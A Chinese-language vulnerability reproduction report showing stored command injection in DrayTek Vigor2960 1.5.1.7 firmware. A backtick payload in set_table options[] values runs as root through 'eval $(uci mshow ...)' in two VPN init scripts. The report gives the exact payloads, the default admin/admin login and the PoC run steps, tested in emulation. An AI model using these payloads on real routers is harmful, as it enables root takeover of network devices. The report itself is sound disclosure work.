# VULN-settable-opts-mshow-eval —— DrayTek Vigor2960 1.5.1.7 `set_table` 的 `options[]` 值零过滤 → `eval $(uci mshow ...)` 存储型命令注入（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229，`Vigor2960 / 1.5.1.7_Beta`）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `action=set_table`（handler vaddr 0x26aa0）。`config`/`table`/`sectiontype`/`presection` 经过 0xbde0 的 uciname 白名单（字母、数字、`_ - . @ [ ]`），但 `options[]` 数组走 0x15664 → `uci_set`（0xa2c0），**不做任何字符过滤**，任意字节（反引号、空格、引号）原样进 UCI 配置
- 触发机理：DrayTek 的 `uci mshow` 输出 `key="value"`，只把 `"` 和 `$` 转义，**反引号原样输出**；`/etc/init.d/pptp_l2l_dout`（`tunnel_add`，第 188 行）与 `/etc/init.d/sslvpn_l2l_dout`（`tunnel_add`，第 211 行）都用 `eval $(uci mshow ...)` 消费该输出。`set_table` 写完配置后在同一请求里调 `/bin/config_apply <config>` → `apply()` → `tunnel_add`，于是存入的值 `127.0.0.1\`id>/tmp/<marker>\`` 里的反引号命令在 **同一次请求** 中以 root 执行
- 可观察现象（对照 → 触发）：
  - 对照：`pptp_l2l_dout` 加同结构 section，`server_ip=127.0.0.1` → HTTP 200 `status 0`，无 marker 文件
  - 对照（转义验证）：`server_ip=127.0.0.1$(id>/tmp/<m>)` → `status 0`，无 marker（`uci mshow` 把 `$` 转义成 `\$`，`$()` 形式不执行）
  - 上下文：同一触发 payload 不带会话 Cookie → HTTP 200 `{"response": {"status": -10, ...}}`（权限门先拒，无 marker）
  - 触发：`server_ip=127.0.0.1\`id>/tmp/<marker>\`` → HTTP 200 `status 0`，容器内 `/tmp/<marker>`（宿主 `/fw/tmp/<marker>`）内容 `uid=0(root) gid=0(root)`
  - 触发（第二个 sink）：`sslvpn_l2l_dout` 的 `remotesubnet=10.95.0.0/24\`id>/tmp/<marker>\`` → 同样 `status 0`，marker 内容 `uid=0(root) gid=0(root)`；良性 `remotesubnet` 对照无 marker
- 证据（本目录）：
  - `evidence/VULN-settable-opts-mshow-eval.pcap` —— 124 帧真实 dumpcap 抓包（sha256 `e41ce391112bb76ee47f0366704052ec204bd85ffa54fd51b25252ef35175ad8`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-settable-opts-mshow-eval.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 需要**管理员会话**（固件出厂默认口令 `admin/admin`，仅在本地仿真环境使用）；同一 payload 无会话返回 `status -10`
- 需要容器侧读回 marker：PoC 用 `docker exec <容器> cat /fw/tmp/<marker>`（固件 chroot 的 `/tmp` = 容器 `/fw/tmp`）
- `pptp_l2l_dout` 与 `sslvpn_l2l_dout` 出厂为空配置，触发只需一次 `set_table`（add）请求，`config_apply` 由同一请求触发，无需 `/cfgimport`、重启或额外 apply
- 触发值只跑 `id`（重定向进 marker），未做任何破坏性操作；仓库里另外保留 section（非破坏）
- 明确规定不覆盖：真机；`/etc/init.d/ipbindmacs` 第 10 行 `eval $(uci mshow ipbindmacs.ipbindmac_mode)` 的 **restart 路径**（需 `POST /cgi-bin/mainfunction.cgi/cfgimport` 的 multipart 触发 `restart`，hunt 阶段已验证，本次 PoC 未包含）；`/etc/init.d/ipbindmacs` 的 `eval sed`（另见 `VULN-settable-opts-sed-eval`）；`ipsec_policy` 的 `uci show` eval（另见 `VULN-ipsecpolicy-ucishow-eval`）
- `uci mshow` 会转义 `$`，所以 `$()` 形式不执行（PoC 里有对照）；反引号形式才成立

## 3. 复现环境

- 固件：`Vigor2960 1.5.1.7`（revision 8229）UBIFS rootfs 解包到镜像 `/fw`；架构 ARM 32-bit EABI4 LSB（glibc 2.7）
- 容器内 `qemu-arm-static` + `chroot /fw` 跑原厂 lighttpd（mod_cgi 调 `mainfunction.cgi`），`/etc/config` → `/etc/persistence/config`、`/etc/passwd` → `/etc/persistence/data/passwd`；固件的 `/tmp` 对应容器 `/fw/tmp`
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 <镜像 1.5.1.7>`（**本次验证实例**用的是容器 `vigor2960-rv4`、宿主端口 `18124`，抓包 filter `tcp port 18124`）；验证完 `docker rm -f`
- 容器内只有 lighttpd 在跑；本漏洞不依赖其它 daemon（`config_apply` 找不到 daemon 只会打印错误，不影响 eval）

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
timeout 90 bash -c 'until curl -s --noproxy "*" -o /dev/null -w "%{http_code}" \
  http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done'
cd "$PROJ"
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
  poc/vuln-settable-opts-mshow-eval.py --target http://127.0.0.1:18096 \
  --cve VULN-settable-opts-mshow-eval --project "$PROJ" \
  --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 单独试跑：`REPRO_NONCE=RV-xxx VIGOR_CONTAINER=vigor2960-1517 python3 poc/vuln-settable-opts-mshow-eval.py --target http://127.0.0.1:18096`。

本次生成该 PCAP 的实例：容器 `vigor2960-rv4`、端口 `18124`、抓包 filter `tcp port 18124`（`evidence/MAP.tsv` 可查）。换端口时把 `--target`、`--capture-port` 和 `VIGOR_CONTAINER` 同步改掉即可。PoC 每次运行用 nonce 派生 marker / section 名，可重复执行。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-settable-opts-mshow-eval.pcap`，124 帧，sha256 `e41ce391112bb76ee47f0366704052ec204bd85ffa54fd51b25252ef35175ad8`
- 本次运行 nonce：`RV-903c8a8e0d8bf91be82859e2`（见 `MANIFEST.json`；PCAP 原始字节里可检索到），`verified_at` `2026-12-22T04:15:53Z`
- 抓包溯源（`evidence/MAP.tsv`）：iface=`any`，filter=`tcp port 18124`，started_at=`2026-12-22T04:05:48Z`，stopped_at=`2026-12-22T04:06:21Z`，tag=`rv-VULN-settable-opts-mshow-eval-1797912348-2481624`
- 复核：`capinfos evidence/VULN-settable-opts-mshow-eval.pcap`；`grep -a 'RV-903c8a8e0d8bf91be82859e2' evidence/VULN-settable-opts-mshow-eval.pcap`
- 逐流摘要（`tshark -r ... -Y 'http.response' -T fields -e frame.number -e http.response.code -e http.file_data` 解码后；共 8 个 POST / 8 个响应；全部请求带 `X-Repro-Nonce` 头）：

| 帧 | 请求（POST `/cgi-bin/mainfunction.cgi`，解码后） | 响应帧 | 响应 |
|---|---|---|---|
| 6 | `action=get_validation_code` | 12 | 200 `disable` |
| 20 | `action=login`（`admin/admin` 的 base64） | 26 | 200 `admin` + `Set-Cookie: SESSION_ID_VIGOR` |
| 36 | `set_table` add `pptp_l2l_dout.rv4mRV903c8a8e_a`，`server_ip=127.0.0.1\`id>/tmp/rv4msh_RV903c8a8e_anon\``，**无**会话（上下文） | 42 | 200 `status -10` |
| 52 | `set_table` add `pptp_l2l_dout.rv4mRV903c8a8e_c`，`server_ip=127.0.0.1`（良性对照） | 58 | 200 `status 0` |
| 68 | `set_table` add `pptp_l2l_dout.rv4mRV903c8a8e_d`，`server_ip=127.0.0.1$(id>/tmp/rv4msh_RV903c8a8e_dol)`（`$()` 对照） | 74 | 200 `status 0` |
| 84 | `set_table` add `pptp_l2l_dout.rv4mRV903c8a8e_p`，`server_ip=127.0.0.1\`id>/tmp/rv4msh_RV903c8a8e_pptp\``（**触发**） | 90 | 200 `status 0` |
| 100 | `set_table` add `sslvpn_l2l_dout.rv4mRV903c8a8e_sc`，`remotesubnet=10.95.0.0/24`（第二 sink 良性对照） | 106 | 200 `status 0` |
| 116 | `set_table` add `sslvpn_l2l_dout.rv4mRV903c8a8e_st`，`remotesubnet=10.95.0.0/24\`id>/tmp/rv4msh_RV903c8a8e_ssl\``（**触发 2**） | 120 | 200 `status 0` |

### 5.2 关键响应 / 容器观测

- 触发（帧 84→90）后容器内 `/fw/tmp/rv4msh_RV903c8a8e_pptp` = `uid=0(root) gid=0(root)\n`（24 字节），来自 `eval $(uci mshow pptp_l2l_dout.rv4mRV903c8a8e_p ...)` 展开后的反引号命令
- 触发 2（帧 116→120）后 `/fw/tmp/rv4msh_RV903c8a8e_ssl` = `uid=0(root) gid=0(root)\n`
- 良性对照（帧 52/68/100）后对应 marker **都不存在**；`$()` 对照（帧 68）后 `/fw/tmp/rv4msh_RV903c8a8e_dol` 不存在（`uci mshow` 把 `$` 转义）
- 无会话上下文（帧 36→42）：`{"response": {"status": -10,...}}`，未写入、无 marker
- 存储值原样：`chroot /fw /sbin/uci get pptp_l2l_dout.rv4mRV903c8a8e_p.server_ip` → `127.0.0.1\`id>/tmp/rv4msh_RV903c8a8e_pptp\``（PoC 的 "store" 检查，PCAP 之后的容器侧读回）
- 每次请求都带 `X-Repro-Nonce: RV-903c8a8e0d8bf91be82859e2`；该值同时出现在 PCAP 与 marker 文件名/响应里

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 认证 | `action=login`（admin/admin） | 返回 `admin` + `SESSION_ID_VIGOR` | 200 `admin`，带 `SESSION_ID_VIGOR` |
| 上下文 | 触发 payload，无 Cookie | 权限门拒绝（-10），无 marker | 200 `status -10`，无 marker |
| 对照 1 | `pptp_l2l_dout` add，`server_ip=127.0.0.1` | `status 0`，无 marker | 200 `status 0`，无 marker |
| 对照 2 | `server_ip=127.0.0.1$(...)` | `$` 被 `uci mshow` 转义，不执行 | 200 `status 0`，无 marker |
| 触发 1 | `server_ip=127.0.0.1\`id>/tmp/<m>\`` | `eval $(uci mshow ...)` 执行 `id`，marker=root | 200 `status 0`，marker `uid=0(root) gid=0(root)` |
| 对照 3 | `sslvpn_l2l_dout` add，良性 `remotesubnet` | 无 marker | 无 marker |
| 触发 2 | `sslvpn_l2l_dout` `remotesubnet=...\`id>/tmp/<m>\`` | marker=root | marker `uid=0(root) gid=0(root)` |
| 存储 | `uci get ...server_ip` | 原样返回未过滤 payload | `127.0.0.1\`id>/tmp/...\`` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真（`chroot /fw`，仅 vendor lighttpd + mainfunction.cgi）验证，未上真机；未验证 WAN 侧暴露
- 只动态验证了 `pptp_l2l_dout.server_ip`（第 188 行）与 `sslvpn_l2l_dout.remotesubnet`（第 211 行）两处 `eval $(uci mshow ...)`；`/etc/init.d/ipbindmacs` 第 10 行的 restart 路径（需 `/cfgimport` multipart 触发 `restart`）**本次未包含**，只在 hunt 阶段验证过
- `pptp_l2l_dout` 第 30/470 行、`sslvpn_l2l_dout` 第 32/130/159/446/463/479/497 行的 `eval $(uci mshow ...)` 未逐一动态触发（同一模式，静态已列出）
- `openvpn` 的 `eval`（只拼常量）与 `/bin/config_apply` 的 `eval \$$conf`（包名受 0xbde0）未发现可利用点，未测
- 只在已启用的 `pptp_l2l_dout`/`sslvpn_l2l_dout` 配置上验证；真机上 `config_apply` 可能因缺少 daemon 而打印错误但不影响 eval（本次日志见 `/bin/config_apply: ... Syntax error` 等噪声）
- 注入只执行 `id` 并写入 marker，未做持久化/横向利用
- hunt 阶段证据在 `../draytek_vigor2960_1.5.1.7_hunt7/hunt/findings/VULN-settable-opts-mshow-eval.md`，与本复现交付互相独立

## 8. 参考

- 本固件静态分析：`mainfunction.cgi` `set_table` handler 0x26aa0、写循环 0x18648、0xbde0 校验 0x18708..0x18758、options 分支 0x18814/0x1882c → 0x15664 → `uci_set` 0xa2c0、hook 0x17758（`/bin/config_apply`）；rootfs 脚本 `/etc/init.d/pptp_l2l_dout` 第 188 行、`/etc/init.d/sslvpn_l2l_dout` 第 211 行
- 相关历史公告（不同版本）：CVE-2026-129452、CVE-2026-113389（Vigor2960 1.5.1.6 `set_table` jsondata/sectiontype，NVD 称 1.5.1.7 修复）；本复现说明 1.5.1.7 的 `options[].value` 仍未过滤
- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
